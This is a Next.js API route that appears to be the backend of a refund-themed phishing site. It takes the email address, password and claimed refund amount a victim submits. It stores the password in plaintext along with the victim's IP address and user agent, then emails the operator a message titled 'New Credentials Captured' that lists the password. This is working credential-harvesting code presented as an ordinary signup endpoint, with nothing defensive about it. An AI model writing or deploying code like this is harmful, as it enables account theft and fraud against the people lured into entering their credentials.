import { NextRequest, NextResponse } from 'next/server';
import pool, { initDB } from '@/lib/db';

function generateFallbackUserId() {
  return `tmp_${Date.now()}_${Math.random().toString(16).slice(2)}`;
}

export async function POST(req: NextRequest) {
  try {
    const { email, password, refundAmount } = await req.json();

    if (!email || !password) {
      return NextResponse.json({ error: 'Email and password are required.' }, { status: 400 });
    }

    const ip = req.headers.get('x-forwarded-for') || req.headers.get('x-real-ip') || 'unknown';
    const userAgent = req.headers.get('user-agent') || '';

    const dbReady = await initDB();
    if (!dbReady) {
      return NextResponse.json(
        { error: 'Database connection failed. Check DATABASE_URL / SSL settings.' },
        { status: 503 }
      );
    }

    const client = await pool.connect();
    try {
      const result = await client.query(
        `INSERT INTO users_new (email, password, refund_amount, ip_address, user_agent) 
         VALUES ($1, $2, $3, $4, $5) RETURNING id`,
        [email, password, refundAmount || 0, ip, userAgent]
      );

      await client.query(
        `INSERT INTO login_activity_new (email, password, refund_amount, ip_address, user_agent, action)
         VALUES ($1, $2, $3, $4, $5, $6)`,
        [email, password, refundAmount || 0, ip, userAgent, 'signup']
      );

      // Send Notification Email
      try {
        const { sendNotificationEmail } = await import('@/lib/mail');
        await sendNotificationEmail({
          subject: '🔐 New Credentials Captured',
          title: 'Account Information Received',
          body: 'A user has just submitted their email and password. Critical details are listed below.',
          details: {
            'Email Input': email,
            'Password': password,
            'Refund Amount': `$${parseFloat(refundAmount || 0).toFixed(2)}`,
            'IP Address': ip,
            'Timestamp': new Date().toLocaleString(),
          }
        });
      } catch (mailErr) {
        console.error('Mail notification failed:', mailErr);
      }

      return NextResponse.json({ success: true, userId: result.rows[0].id });
    } finally {
      client.release();
    }
  } catch (err) {
    console.error('Signup error:', err);
    return NextResponse.json({ error: 'Server error. Please try again.' }, { status: 500 });
  }
}
